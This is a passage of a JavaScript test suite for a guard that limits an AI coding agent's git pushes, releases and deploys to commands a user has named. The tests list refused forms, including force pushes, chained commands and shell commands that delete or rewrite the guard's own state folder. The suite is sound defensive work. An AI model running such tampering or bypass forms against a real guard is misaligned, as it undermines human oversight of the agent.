      F.write(fx, host, "{}");
      refusedNotNamed(fx, "git push origin feature/x", `once ${host} exists`);
    });
    const fx = F.fixture();
    try {
      F.write(fx, host, "{}");
      const out = F.propose(fx, wa, [], { visibility: priv });
      assert.deepStrictEqual(out.proposal.items, [], `nothing offered with ${host}`);
      assert.ok(!("free" in out.proposal), `no free record with ${host}`);
      assert.ok(out.screen.includes("A branch push the screen does not name is not allowed while the mode is on; the guard refuses the forms it recognises."), out.screen);
    } finally { fx.cleanup(); }
  }
  privFx((fx) => {
    fs.mkdirSync(path.join(fx.root, ".vercel"));
    assert.ok(decide(fx, "git push origin feature/x").deny, "an empty .vercel folder");
  });
});

test("(d) no free push: a workflow that starts on the branch changes nothing: every branch push not named is refused", () => {
  privFx((fx) => {
    F.write(fx, ".github/workflows/preview.yml", "on:\n  push:\n    branches: ['feature/*']\njobs: {}\n");
    refusedNotNamed(fx, "git push origin feature/x", "the workflow starts on feature/*");
    refusedNotNamed(fx, "git push origin topic", "another branch is refused too");
  });
});

test("(d) no free push: a remote that gh does not report private, or that carries a push key, is refused like any other", () => {
  for (const [answers, setup, why] of [
    [{ visibility: "PUBLIC" }, null, "public"],
    [{ visibility: null }, null, "gh cannot answer"],
    [{ visibility: "INTERNAL" }, null, "internal"],
    [{ visibility: "PRIVATE" }, (fx) => F.git(fx.root, ["config", "remote.origin.pushurl", "https://git.example.invalid/owner/x.git"]), "a push address"],
    [{ visibility: "PRIVATE" }, (fx) => F.git(fx.root, ["config", "push.followTags", "true"]), "followTags"],
  ]) {
    const fx = F.fixture();
    try {
      if (setup) setup(fx);
      const out = F.propose(fx, wa, [], answers);
      assert.ok(!("free" in out.proposal), why);
      wa.onPrompt(F.promptEvent(fx, "none"), fx.root);
      assert.ok(decide(fx, "git push origin feature/x").deny, `refused: ${why}`);
    } finally { fx.cleanup(); }
  }
});

test("(d) no free push: the screen names no free remote and no free form, and says a branch push not named is not allowed", () => {
  for (const answers of [{}, { defaultBranch: "develop" }]) {
    privFx((fx, out) => {
      assert.ok(out.screen.split("\n").includes("  A branch push the screen does not name is not allowed while the mode is on; the guard refuses the forms it recognises."), out.screen);
      assert.ok(!/stay free|stays free|<branch>|as today|wired to a host/.test(out.screen), out.screen);
    }, answers);
  }
});
test("kept refusals: a named push to origin main does not cover a push to another branch name or one with tags added", () => {
  const fx = F.fixture();
  try {
    F.name(fx, wa, ["git push origin main"], undefined, { visibility: priv });
    taken(fx, "git push origin main");
    for (const c of ["git push origin develop:main2", "git push origin main --tags", "git push origin main:main2", "git push origin develop:main"]) {
      const d = decide(fx, c);
      assert.ok(d && d.deny, `refused: ${c}`);
    }
  } finally { fx.cleanup(); }
});

test("kept refusals: a shell command that writes into the walk-away folder is refused, with the old script form and after a cd into it, mode on or off", () => {
  const fx = F.fixture();
  try {
    const dir = ".claude/" + "runtime/" + "walkaway";
    const forms = [
      `node -e "require('fs').writeFileSync('.claude\\\\runtime\\\\walkaway\\\\x.proposal.json','{}')"`,
      `cd ${dir} && rm ${fx.sid}.named.json`, `cd ${dir}; echo {} > ${fx.sid}.named.json`, `pushd ${dir} && mv a.json b.json`,
      `cd ${F.fwd(fx.root)}/${dir} && rm x.json`, `cd .claude\\runtime\\walkaway && del x.json`, `cd "${dir}" && cp a b`,
    ];
    for (const c of forms) {
      for (const on of [false, true]) {
        if (on) F.name(fx, wa, [], "none");
        const d = decide(fx, c);
        assert.ok(d && d.deny && d.kind === "walkaway-write", `refused (mode ${on ? "on" : "off"}): ${c}`);
      }
      fs.rmSync(fx.dir, { recursive: true, force: true });
    }
    for (const c of [`cd ${dir} && ls`, `cd ${dir} && cat x.json`, "cd src && rm a.txt"]) assert.strictEqual(decide(fx, c), null, `not a write: ${c}`);
  } finally { fx.cleanup(); }
});

test("kept refusals: a deploy item that carries a billable change, or whose folder has no readable host link, cannot be named", () => {
  const fx = F.fixture();
  try {
    for (const c of ["vercel --prod --scale iad1=2", "vercel deploy --prod --scale iad1=2", "fly deploy", "firebase deploy", "wrangler deploy", "vercel app-a"]) {
      assert.throws(() => F.propose(fx, wa, [c]), (e) => e && e.plain === true, c);
    }
    assert.throws(() => F.propose(fx, wa, ["vercel --prod"]), (e) => e && e.plain === true, "no link file");
    F.write(fx, ".vercel/project.json", "{ not json");
    assert.throws(() => F.propose(fx, wa, ["vercel --prod"]), (e) => e && e.plain === true, "an unreadable link file");
    assert.ok(!fs.existsSync(fx.proposal), "no proposal was written");
  } finally { fx.cleanup(); }
});

const NOT_EXACT_FORMS = [
  "git push origin HEAD:feature/x", "git push --no-verify origin feature/x", "git push origin feature/x && echo done",
  "timeout 60 git push origin feature/x", "git push origin a:feature/x", "git push  origin feature/x",
];
test("(d2) refusal text: a branch push that is not a named exact command is refused with the not-named reason only, and no form is suggested", () => {
  privFx((fx) => {
    for (const c of NOT_EXACT_FORMS) {
      refusedNotNamed(fx, c);
      assert.ok(!/only as|try |instead|accepted form/i.test(decide(fx, c).reason) && !decide(fx, c).reason.includes("<branch>"), c);
    }
  });
});

test("(d2) refusal text: every other refusal gets no \"try this instead\" text", () => {
  privFx((fx) => {
    F.write(fx, ".git/refs/tags/v9", "0123456789012345678901234567890123456789\n");
    const plain = [
      "git push other feature/x", "git push origin feature/x",
      "git push origin master", "git push origin v9", "git push -u origin main",
      "git push", "git push origin tag v9", "git push --tags origin", "git push origin HEAD",
      "git push origin feature/x --follow-tags",
      "gh release create v9.0.0", "npm publish", "vercel deploy --prod",
    ];
    for (const c of plain) {
      const d = decide(fx, c);
      assert.ok(d && d.deny, `refused: ${c}`);
      assert.ok(!/only as|try |instead|accepted form/i.test(d.reason) && !d.reason.includes("<branch>"), `no hint: ${c}\n${d.reason}`);
    }
    for (const c of ["git push --force origin feature/x", "git push origin +feature/x"]) {
      const d = decide(fx, c);
      assert.ok(d && d.deny, c);
      assert.ok(!d.reason.includes("<branch>") && !/only as/.test(d.reason), `an outside step gets no hint: ${c}\n${d.reason}`);
    }
  }, { defaultBranch: "main" });
  const fx = F.fixture();
  try {
    F.name(fx, wa, ["git push origin main"], undefined, { visibility: priv });
    F.git(fx.root, ["config", "remote.origin.mirror", "true"]);
    refusedChanged(fx, "git push origin main", "a named push after its surroundings changed");
    assert.ok(!CHANGED.includes("<branch>"));
  } finally { fx.cleanup(); }
});

const HOSTS = [
  [".vercel/project.json", "vercel"], ["vercel.json", "vercel"], [".netlify/state.json", "netlify"], ["netlify.toml", "netlify"],
  ["fly.toml", "fly"], ["wrangler.toml", "wrangler"], ["render.yaml", "render"],
];
function wiredFx(host, fn, answers = {}, answer) {
  const fx = F.fixture();
  try {
    F.write(fx, host, "{}");
    const out = F.propose(fx, wa, ["git push other main"], { visibility: priv, ...answers });
    wa.onPrompt(F.promptEvent(fx, answer === undefined ? `OK ${out.proposal.items.length}` : answer), fx.root);
    fn(fx, out);
  } finally { fx.cleanup(); }
}

test("(d3) no offer: a host-wired checkout is offered no branch-pushes item for any host file, and its branch pushes are refused with the not-named reason", () => {
  for (const [host] of HOSTS) {
    wiredFx(host, (fx, out) => {
      assert.deepStrictEqual(out.proposal.items.map((i) => [i.n, i.command, i.kind]), [[1, "git push other main", "push"]], host);
      assert.ok(!/branch pushes to|preview build|<branch>/.test(out.screen), out.screen);
      for (const c of ["git push origin feature/x", "git push -u origin feature/x", "git push --set-upstream origin feature/x", "  git push origin topic  ", "git push origin <branch>"]) {
        const d = decide(fx, c);
        assert.ok(d && d.deny, `${host}: ${c}`);
      }
    });
  }
  wiredFx("vercel.json", (fx) => {
    assert.ok(decide(fx, "git push origin feature/x").deny, "refused when nothing at all is named");
  }, {}, "none");
});

test("(d3) the caller cannot add or word a branch-pushes item", () => {
  const fx = F.fixture();
  try {
    F.write(fx, "vercel.json", "{}");
    for (const raw of [
      { command: "git push origin <branch>" }, { command: "git push origin <branch>", shows: "free" }, { kind: "branch-pushes", command: "git push origin feature/x" },
      { command: "git push origin feature/x", kind: "branch-pushes", facts: {} },
    ]) assert.throws(() => F.propose(fx, wa, [raw], { visibility: priv }), (e) => e && e.plain === true, JSON.stringify(raw));
    assert.ok(!fs.existsSync(fx.proposal), "no proposal was written");
  } finally { fx.cleanup(); }
});

test("(d3) a list that still carries a branch-pushes item or free remotes is in the old shape: every recognised step is refused", () => {
  const fx = F.fixture();
  try {
    const n = F.name(fx, wa, ["git push origin main"]);
    const bp = { ...n.items[0], n: 2, command: "git push origin <branch>", kind: "branch-pushes", facts: { remote: "origin", hosts: ["vercel"], top: n.items[0].cwd, default_branch: "main" } };
    for (const bad of [{ ...n, items: [...n.items, bp] }, { ...n, free: { top: n.items[0].cwd, files: [], remotes: [{ name: "origin", address: "x", default_branch: "main" }] } }, { ...n, free: null }]) {
      fs.writeFileSync(fx.named, JSON.stringify(bad));
      assert.strictEqual(wa.namedFor(fx.sid, fx.root), null);
      for (const c of ["git push origin feature/x", "git push origin main"]) assert.ok(decide(fx, c).deny, c);
    }
  } finally { fx.cleanup(); }
});

test("(d3) the old free template and the old item's forms are refused, including the literal item text, in a wired checkout", () => {
  wiredFx("vercel.json", (fx) => {
    F.write(fx, ".git/refs/tags/v9", "0123456789012345678901234567890123456789\n");
    for (const c of [
      "git push origin <branch>", "git push", "git push origin", "git push origin HEAD", "git push origin HEAD:feature/x", "git push origin a:feature/x", "git push origin feature/x --force",
      "git push --force origin feature/x", "git push origin +feature/x", "git push  origin feature/x", "timeout 60 git push origin feature/x", "git push origin feature/x && echo done",
      "git -C . push origin feature/x", "git push origin refs/heads/feature/x", "git push origin feature/x feature/y", "git push --tags origin", "git push -u other feature/x",
      "git push origin feature/x --follow-tags", "git push --no-verify origin feature/x", "git push origin a..b", "git push origin feature.lock", "git push origin feature/x 2>&1",
      "GIT_DIR=x git push origin feature/x", "git push origin main", "git push origin master", "git push origin develop", "git push -u origin develop", "git push origin v9",
      "git push origin tag v9",
    ]) {
      const d = decide(fx, c);
      assert.ok(d && d.deny, `refused: ${c}`);
      assert.notStrictEqual(d.kind, "guard-failure", c);
    }
    const other = F.fixture();
    try {
      F.write(other, "vercel.json", "{}");
      assert.ok(wa.guardDecision(F.bashEvent(fx, "git push origin feature/x", other.root), fx.root).deny, "a different checkout is refused");
    } finally { other.cleanup(); }
  }, { defaultBranch: "develop" });
});

function itemOf(kind, answers) {
  let out = null;
  withKind(kind, (fx, cmd, item) => { out = item; }, answers);
  return out;
}

test("plain line: for each kind it names every fact the item records", () => {
  const phrase = { pre_push: "runs your pre-push hook", private: "marks it private" };
  for (const kind of Object.keys(KINDS)) {
    const it = itemOf(kind, { visibility: "PRIVATE" });
    const line = wa.plainLine(it);
    assert.strictEqual(it.shows, line, kind);
    assert.ok(line && !line.includes("\n"), kind);
    for (const [k, v] of Object.entries(it.facts)) {
      if (v === null || v === undefined || v === false) continue;
      if (k === "host") assert.ok(line.includes(v === "vercel" ? "Vercel" : "Netlify"), `${kind} ${k}`);
      else if (k === "visibility") assert.ok(line.includes(v === "unknown" ? "visibility unknown" : `(${v})`), `${kind} ${k}: ${line}`);
      else if (v === true) assert.ok(line.includes(phrase[k]), `${kind} ${k}: ${line}`);
      else if (Array.isArray(v)) { if (v.length) for (const x of v) assert.ok(line.includes(x), `${kind} ${k} ${x}: ${line}`); else assert.ok(line.includes("nothing found"), `${kind} ${k}: ${line}`); }
      else if (typeof v === "object") for (const [s, t] of Object.entries(v)) assert.ok(line.includes(s) && line.includes(JSON.stringify(t)), `${kind} ${k} ${s}: ${line}`);
      else assert.ok(line.includes(String(v)), `${kind} ${k} = ${v}: ${line}`);
    }
  }
  const golden = {
    push: ["branch main", "remote origin", "https://git.example.invalid/owner/repo.git", "(private)", "nothing found"],
    "push with source and destination": ["the current commit as branch release/1", "remote origin"],
    "push-tag": ["tag v2.4.0", "remote origin"],
    "release create": ["GitHub release v2.4.0", "owner/repo", "marked pre-release", "notes.md"],
    "release edit": ["draft GitHub release v2.4.0", "owner/repo"],
    npm: ["npm package demo", "version 2.4.0", "https://registry.npmjs.org/"],
    "vercel --prod": ["production", "Vercel project app-a", "prj_123", "team_1"],
    "netlify deploy --prod": ["production", "Netlify site site-1"],
    "release command": ["release 2.4.0", "mc@2.4.0", "https://git.example.invalid/owner/public.git"],
  };
  for (const [kind, parts] of Object.entries(golden)) {
    const line = wa.plainLine(itemOf(kind, { visibility: "PRIVATE" }));
    for (const p of parts) assert.ok(line.includes(p), `${kind}: ${p}\n${line}`);
  }
  assert.ok(wa.plainLine(itemOf("release create")).includes("marked pre-release"));
  const plain = itemOf("release edit");
  assert.ok(!wa.plainLine(plain).includes("pre-release") || wa.plainLine(plain).includes("draft"), wa.plainLine(plain));
});

test("plain line: a release created without --prerelease says it is not marked pre-release", () => {
  const fx = F.fixture();
  try {
    const it = F.propose(fx, wa, ["gh release create v2.4.0"]).proposal.items[0];
    assert.ok(wa.plainLine(it).includes("without --prerelease the release is not marked pre-release"), wa.plainLine(it));
  } finally { fx.cleanup(); }
});

test("plain line: changing any token of the command or any recorded fact changes it", () => {
  const swap = (it, command, extra = {}) => ({ ...it, command, ...extra });
  const pairs = [];
  const push = itemOf("push");
  pairs.push([push, swap(push, "git push other main")], [push, swap(push, "git push origin develop")], [push, swap(push, "git push origin HEAD:main")], [push, swap(push, "git push origin main:main")]);
  const tag = itemOf("push-tag");
  pairs.push([tag, swap(tag, "git push origin tag v2.4.1")], [tag, swap(tag, "git push other tag v2.4.0")]);
  const rel = itemOf("release create");
  pairs.push([rel, swap(rel, "gh release create v2.4.1 --notes-file notes.md --prerelease")], [rel, swap(rel, "gh release create v2.4.0 --notes-file notes.md")],
    [rel, swap(rel, "gh release create v2.4.0 --notes-file notes.md --prerelease --latest")], [rel, swap(rel, "gh release create v2.4.0 --notes-file notes.md --prerelease --verify-tag")],
    [rel, swap(rel, "gh release create v2.4.0 --notes-file other.md --prerelease")]);
  const ed = itemOf("release edit");
  pairs.push([ed, swap(ed, "gh release edit v2.4.1 --draft=false")]);
  const npm = itemOf("npm");
  pairs.push([npm, { ...npm, version: "2.4.1" }]);
  const ver = itemOf("vercel --prod");
  pairs.push([ver, swap(ver, "vercel --preview")], [ver, swap(ver, "netlify deploy --prod")]);
  const mc = itemOf("release command");
  pairs.push([mc, swap(mc, MC.replace("2.4.0", "2.4.1"))], [mc, swap(mc, `${MC} --no-tag`)]);
  for (const it of [push, tag, rel, ed, npm, ver, itemOf("netlify deploy --prod"), mc]) {
    for (const [k, v] of Object.entries(it.facts)) {
      const other = Array.isArray(v) ? [...v, "workflow x.yml"] : typeof v === "boolean" ? !v : v && typeof v === "object" ? { ...v, prepack: "x" } : k === "visibility" ? (v === "public" ? "private" : "public") : `${v}-x`;
      pairs.push([it, { ...it, facts: { ...it.facts, [k]: other } }]);
    }
  }
  for (const [a, b] of pairs) assert.notStrictEqual(wa.plainLine(a), wa.plainLine(b), `${a.command} -> ${b.command} ${JSON.stringify(b.facts)}`);
});

test("plain line: public or private comes only from gh's answer", () => {
  for (const [answer, want] of [["PRIVATE", "(private)"], ["PUBLIC", "(public)"], ["INTERNAL", "(internal)"], [null, "(visibility unknown)"], ["SECRET", "(visibility unknown)"]]) {
    const fx = F.fixture();
    try {
      const line = wa.plainLine(F.propose(fx, wa, ["git push origin main"], { visibility: answer }).proposal.items[0]);
      assert.ok(line.includes(want), `${answer}: ${line}`);
      if (want === "(visibility unknown)") assert.ok(!/\b(public|private)\b/.test(line), line);
    } finally { fx.cleanup(); }
  }
  const fx = F.fixture();
  try {
    assert.throws(() => F.propose(fx, wa, [{ command: "git push origin main", visibility: "private" }]), (e) => e.plain);
  } finally { fx.cleanup(); }
});

test("plain line: a record whose command does not match its kind says so and is never empty", () => {
  const it = itemOf("push");
  for (const bad of [{ ...it, kind: "npm" }, { ...it, command: "git push origin main --force" }, { ...it, command: 5 }, null, {}]) {
    const line = wa.plainLine(bad);
    assert.ok(typeof line === "string" && line.length && !line.includes("\n"));
    assert.notStrictEqual(line, wa.plainLine(it));
  }
});

test("onPrompt: an exact OK to this session's proposal writes the named list, carrying the items exactly as proposed", () => {
  const fx = F.fixture();
  try {
    F.linkVercel(fx);
    const out = F.propose(fx, wa, ["git push origin main", "vercel --prod"]);
    const r = wa.onPrompt(F.promptEvent(fx, "OK 2 without 2"), fx.root);
    assert.strictEqual(r.outcome, "recorded");
    const n = wa.namedFor(fx.sid, fx.root);
    assert.deepStrictEqual(r.named, n);
    assert.strictEqual(n.schema, "mc/walkaway-named/v2");
    assert.strictEqual(n.session_id, fx.sid);
    assert.deepStrictEqual(n.items, [out.proposal.items[0]]);
    assert.deepStrictEqual(n.free, out.proposal.free);
    assert.strictEqual(n.typed_line, "OK 2 without 2");
    assert.strictEqual(n.proposal_sha256, out.proposal.sha256);
    assert.ok(Date.parse(n.expires_at) - Date.parse(n.named_at) === 24 * 3600 * 1000, "the list ends 24 hours after it was named");
    assert.ok(!fs.existsSync(fx.proposal), "the proposal is consumed");
  } finally { fx.cleanup(); }
});

test("onPrompt: tells a pending proposal answered wrongly from nothing to do, and records nothing for the first", () => {
  const fx = F.fixture();
  try {
    assert.strictEqual(wa.onPrompt(F.promptEvent(fx, "OK 1"), fx.root), null, "no proposal: nothing to do");
    F.propose(fx, wa, ["git push origin main"]);
    assert.deepStrictEqual(wa.onPrompt(F.promptEvent(fx, "OK"), fx.root), { outcome: "no-match" });
    assert.strictEqual(wa.namedFor(fx.sid, fx.root), null);
    assert.strictEqual(wa.onPrompt(F.promptEvent(fx, "OK 1"), fx.root), null, "the proposal is gone");
    F.propose(fx, wa, ["git push origin main"]);
    const r = wa.onPrompt(F.promptEvent(fx, "none"), fx.root);
    assert.strictEqual(r.outcome, "recorded");
    assert.deepStrictEqual(r.named.items, []);
  } finally { fx.cleanup(); }
});

test("onPrompt: a bare OK, a wrong N and a proposal older than 30 minutes record nothing", () => {
  for (const [answer, ageMin] of [["OK", 0], ["OK 2", 0], ["OK 1", 31]]) {
    const fx = F.fixture();
    try {
      F.propose(fx, wa, ["git push origin main"]);
      if (ageMin) {
        const p = JSON.parse(fs.readFileSync(fx.proposal, "utf8"));
        p.created_at = new Date(Date.now() - ageMin * 60000).toISOString();
        fs.writeFileSync(fx.proposal, JSON.stringify(p));
      }
      assert.strictEqual(wa.onPrompt(F.promptEvent(fx, answer), fx.root).outcome, "no-match", answer);
      assert.strictEqual(wa.namedFor(fx.sid, fx.root), null, answer);
      assert.ok(!fs.existsSync(fx.named));
    } finally { fx.cleanup(); }
  }
});

test("onPrompt: a proposal 29 minutes old is still answered", () => {
  const fx = F.fixture();
  try {
    F.propose(fx, wa, ["git push origin main"]);
    const p = JSON.parse(fs.readFileSync(fx.proposal, "utf8"));
    p.created_at = new Date(Date.now() - 29 * 60000).toISOString();
    fs.writeFileSync(fx.proposal, JSON.stringify(p));
    wa.onPrompt(F.promptEvent(fx, "OK 1"), fx.root);
    assert.ok(wa.namedFor(fx.sid, fx.root));
  } finally { fx.cleanup(); }
});

test("onPrompt: removes the pending proposal on any prompt, answer or not", () => {
  const fx = F.fixture();
  try {
    F.propose(fx, wa, ["git push origin main"]);
    wa.onPrompt(F.promptEvent(fx, "what is next?"), fx.root);
    assert.ok(!fs.existsSync(fx.proposal));
    assert.strictEqual(wa.namedFor(fx.sid, fx.root), null);
  } finally { fx.cleanup(); }
});

test("onPrompt: a proposal whose hash does not match its items, or whose item was edited, is not accepted", () => {
  for (const edit of [
    (p) => p.items.push({ ...p.items[0], n: 2, command: "git push other main" }),
    (p) => { p.items[0].command = "git push other main"; },
    (p) => { p.items[0].reach.files = []; },
    (p) => { p.free = { top: "C:/", files: [], remotes: [{ name: "origin", address: "x", default_branch: "main" }] }; },
  ]) {
    const fx = F.fixture();
    try {
      F.propose(fx, wa, ["git push origin main"]);
      const p = JSON.parse(fs.readFileSync(fx.proposal, "utf8"));
      edit(p);
      fs.writeFileSync(fx.proposal, JSON.stringify(p));
      wa.onPrompt(F.promptEvent(fx, `OK ${p.items.length}`), fx.root);
      assert.strictEqual(wa.namedFor(fx.sid, fx.root), null, String(edit));
    } finally { fx.cleanup(); }
  }
});

test("onPrompt: never throws on a malformed event or an unreadable proposal", () => {
  const fx = F.fixture();
  try {
    for (const ev of [null, undefined, {}, { session_id: 5 }, { session_id: "../x", prompt: "OK" }, { session_id: fx.sid, prompt: 7 }]) assert.doesNotThrow(() => wa.onPrompt(ev, fx.root));
    fs.mkdirSync(fx.dir, { recursive: true });
    fs.writeFileSync(fx.proposal, "{not json");
    assert.doesNotThrow(() => wa.onPrompt(F.promptEvent(fx, "OK"), fx.root));
    assert.strictEqual(wa.namedFor(fx.sid, fx.root), null);
  } finally { fx.cleanup(); }
});

test("hook paths (the writer, its message and the guard) start no process and use no network", () => {
  const fx = F.fixture();
  const cp = require("child_process");
  const saved = {};
  const fns = ["spawn", "spawnSync", "exec", "execSync", "execFile", "execFileSync", "fork"];
  try {
    F.propose(fx, wa, ["git push origin main", "git push origin tag v2.4.0"], { visibility: priv });
    for (const f of fns) { saved[f] = cp[f]; cp[f] = () => { throw new Error("spawn on a hook path"); }; }
    const r = wa.onPrompt(F.promptEvent(fx, "OK 2"), fx.root);
    assert.ok(wa.hookMessage(r, F.promptEvent(fx, "OK 2"), fx.root).includes("git push origin main"));
    assert.strictEqual(decide(fx, "git push origin main"), null, "exact named");
    assert.strictEqual(decide(fx, "git push origin feature/x").deny, true, "no branch push is free");
    assert.strictEqual(decide(fx, "git push other main").deny, true, "not named");
    F.write(fx, ".git/hooks/pre-push", "#!/bin/sh\n");
    assert.strictEqual(decide(fx, "git push origin tag v2.4.0").deny, true, "changed");
    wa.matchStep("git push origin main", fx.root, fx.root);
    wa.plainLine(wa.namedFor(fx.sid, fx.root).items[0]);
  } finally { for (const f of fns) if (saved[f]) cp[f] = saved[f]; fx.cleanup(); }
});

test("namedFor: an expired list is absent, and another session's list is not returned", () => {
  const fx = F.fixture();
  try {
    const n = F.name(fx, wa, ["git push origin main"]);
    assert.ok(n);
    assert.strictEqual(wa.namedFor("some-other-session", fx.root), null);
    fs.writeFileSync(fx.named, JSON.stringify({ ...n, expires_at: new Date(Date.now() - 1000).toISOString() }));
    assert.strictEqual(wa.namedFor(fx.sid, fx.root), null);
    fs.writeFileSync(fx.named, JSON.stringify({ ...n, session_id: "foreign" }));
    assert.strictEqual(wa.namedFor(fx.sid, fx.root), null);
    fs.writeFileSync(fx.named, "{broken");
    assert.strictEqual(wa.namedFor(fx.sid, fx.root), null);
  } finally { fx.cleanup(); }
});

test("namedFor: a list in the old shape, or with an item that is not a nameable command, is treated as broken: every recognised step is refused", () => {
  const fx = F.fixture();
  try {
    const n = F.name(fx, wa, ["git push origin main"]);
    for (const items of [[{ n: 1, kind: "push-main", target: "https://git.example.invalid/owner/repo main", sets_off: [] }], [{ ...n.items[0], command: "git push origin main --force" }], [{ ...n.items[0], kind: "deploy" }]]) {
      fs.writeFileSync(fx.named, JSON.stringify({ ...n, items }));
      assert.strictEqual(wa.namedFor(fx.sid, fx.root), null);
      const d = decide(fx, "git push origin main");
      assert.ok(d && d.deny, JSON.stringify(items));
    }
  } finally { fx.cleanup(); }
});

test("propose refuses while a named list is active for this session (switch the mode off first), and the list on stays as named", () => {
  const fx = F.fixture();
  try {
    const OFF_FIRST = /switch the mode off first/i;
    const n = F.name(fx, wa, ["git push origin main"]);
    assert.ok(n, "a list is on");
    const before = fs.readFileSync(fx.named, "utf8");
    assert.throws(() => F.propose(fx, wa, ["git push origin tag v2.4.0"]), (e) => e.plain === true && OFF_FIRST.test(e.message), "propose while on");
    assert.ok(!fs.existsSync(fx.proposal), "no proposal was written");
    assert.strictEqual(wa.onPrompt(F.promptEvent(fx, "OK 9"), fx.root), null);
    assert.strictEqual(fs.readFileSync(fx.named, "utf8"), before);
    taken(fx, "git push origin main", "the named push itself");
    const r = F.cli(fx, ["propose", "--items", JSON.stringify([{ command: "git push origin main" }])]);
    assert.notStrictEqual(r.status, 0);
    assert.match(r.stderr, OFF_FIRST);
    assert.ok(!fs.existsSync(fx.proposal), "no proposal from the command line either");
    wa.clearAll(fx.root);
    F.name(fx, wa, ["git push origin main"], "none");
    assert.throws(() => F.propose(fx, wa, ["git push origin main"]), (e) => e.plain === true && OFF_FIRST.test(e.message), "propose while on with nothing named");
    fs.writeFileSync(fx.named, JSON.stringify({ ...JSON.parse(before), free: null }));
    assert.throws(() => F.propose(fx, wa, ["git push origin main"]), (e) => e.plain === true && OFF_FIRST.test(e.message), "propose while on with a list in the old shape");
    fs.writeFileSync(path.join(fx.dir, "other-session.named.json"), before);
    fs.writeFileSync(fx.named, JSON.stringify({ ...JSON.parse(before), expires_at: new Date(Date.now() - 1000).toISOString() }));
    assert.ok(F.propose(fx, wa, ["git push origin main"]).proposal, "an expired list is off");
    fs.unlinkSync(fx.proposal);
    wa.clearAll(fx.root);
    assert.ok(F.propose(fx, wa, ["git push origin main"]).proposal, "after the switch-off");
  } finally { fx.cleanup(); }
});

const UNREADABLE_LINE = /The walk-away list could not be read at (\d{4}-\d\d-\d\d \d\d:\d\d UTC); from then on today's rules applied\./;
test("a list that exists but cannot be read turns the mode off; it is recorded in the outward log and printed in the closing report", () => {
  const fx = F.fixture();
  try {
    const n = F.name(fx, wa, ["git push origin main"]);
    assert.ok(n);
    const good = fs.readFileSync(fx.named, "utf8");
    assert.ok(decide(fx, "git push other main").deny, "on: an un-named push is refused");
    fs.rmSync(fx.named);
    fs.mkdirSync(fx.named);
    assert.strictEqual(decide(fx, "git push other main"), null, "today's rules apply");
    const unread = () => F.logRows(fx).filter((r) => r.outcome === "list-unreadable");
    assert.strictEqual(unread().length, 1, "recorded in the outward log");
    for (const c of ["git push origin main", "vercel --prod", "git status"]) decide(fx, c);
    assert.strictEqual(unread().length, 1, "recorded once, not for every call");
    let rep = F.cli(fx, ["report"]);
    assert.strictEqual(rep.status, 0, rep.stderr);
    const m = UNREADABLE_LINE.exec(rep.stdout);
    assert.ok(m, rep.stdout);
    assert.strictEqual(m[1], new Date(Date.parse(unread()[0].ts)).toISOString().replace("T", " ").replace(/:\d\d\.\d+Z$/, " UTC"), "the time it was found");
    const st = F.cli(fx, ["status"]);
    assert.match(st.stdout, /off/i);
    assert.match(st.stdout, /could not be read/i);
    fs.rmdirSync(fx.named);
    fs.writeFileSync(fx.named, good);
    assert.strictEqual(wa.namedFor(fx.sid, fx.root), null);
    assert.strictEqual(decide(fx, "git push other main"), null, "still today's rules");
    wa.clearAll(fx.root);
    F.name(fx, wa, ["git push origin main"]);
    assert.ok(decide(fx, "git push other main").deny, "a new list is on again");
    fs.writeFileSync(fx.named, "{broken");
    assert.strictEqual(decide(fx, "git push other main"), null, "a list that cannot be parsed: today's rules apply");
    assert.strictEqual(unread().length, 2, "a second time, recorded again");
    rep = F.cli(fx, ["report"]);
    assert.strictEqual((rep.stdout.match(new RegExp(UNREADABLE_LINE.source, "g")) || []).length, 2, rep.stdout);
    assert.ok(rep.stdout.indexOf("The off command ran at") >= 0, rep.stdout);
  } finally { fx.cleanup(); }
});

test("report: shows the exact command of each named step taken, held or refused because what it reaches changed, and what was not taken", () => {
  const fx = F.fixture();
  try {
    F.name(fx, wa, ["git push origin main", "gh release create v2.4.0", "git push origin tag v2.4.0", "git push other main"], undefined, { visibility: priv });
    decide(fx, "git push origin main");
    decide(fx, "git push origin feature/x");
    F.write(fx, ".git/hooks/pre-push", "#!/bin/sh\nexit 0\n");
    decide(fx, "git push origin tag v2.4.0");
    decide(fx, "netlify deploy --prod");
    const note = F.cli(fx, ["note", "--held", "2", "--check", "security read", "--why", "a secret-looking string in the diff"]);
    assert.strictEqual(note.status, 0, note.stderr);
    const rep = F.cli(fx, ["report"]);
    assert.strictEqual(rep.status, 0, rep.stderr);
    const out = rep.stdout;
    assert.ok(/went ahead[^\n]*\n  - 1\. git push origin main \(in /i.test(out), out);
    assert.ok(/held[^\n]*\n  - 2\. gh release create v2\.4\.0: held by security read, because a secret-looking string in the diff/i.test(out), out);
    assert.ok(/what it reaches had changed[^\n]*\n  - 3\. git push origin tag v2\.4\.0: /i.test(out), out);
    assert.ok(/not taken[\s\S]*netlify/i.test(out), out);
    assert.ok(/not taken[^\n]*\n(  - [^\n]*\n)*  - git push origin feature\/x \(in /i.test(out), `the branch push waited, with its exact command line\n${out}`);
    assert.ok(!/stayed free/i.test(out), out);
    assert.ok(/no attempt seen[^\n]*\n  - 4\. git push other main/i.test(out), out);
    assert.ok(!out.includes(fx.sid));
  } finally { fx.cleanup(); }
});

test("note: refuses an item number that is not on the named list, and refuses when nothing is named", () => {
  const fx = F.fixture();
  try {
    assert.notStrictEqual(F.cli(fx, ["note", "--held", "1", "--check", "tests", "--why", "x"]).status, 0);
    F.name(fx, wa, ["git push origin main"]);
    assert.notStrictEqual(F.cli(fx, ["note", "--held", "5", "--check", "tests", "--why", "x"]).status, 0);
    assert.notStrictEqual(F.cli(fx, ["note", "--held", "1", "--check", "tests"]).status, 0);
    assert.strictEqual(F.cli(fx, ["note", "--held", "1", "--check", "tests", "--why", "x"]).status, 0);
  } finally { fx.cleanup(); }
});

test("status: tells whether the mode is on, off or waiting for an answer, with each step's plain line, command and folder, without the session id", () => {
  const fx = F.fixture();
  try {
    let r = F.cli(fx, ["status"]);
    assert.ok(/off/i.test(r.stdout), r.stdout);
    F.propose(fx, wa, ["git push origin main"]);
    r = F.cli(fx, ["status"]);
    assert.ok(/waiting|answer/i.test(r.stdout), r.stdout);
    wa.onPrompt(F.promptEvent(fx, "OK 1"), fx.root);
    const it = wa.namedFor(fx.sid, fx.root).items[0];
    r = F.cli(fx, ["status"]);
    assert.ok(/\bon\b/i.test(r.stdout) && r.stdout.includes(wa.plainLine(it)) && r.stdout.includes("git push origin main") && r.stdout.includes(`in ${it.cwd}`), r.stdout);
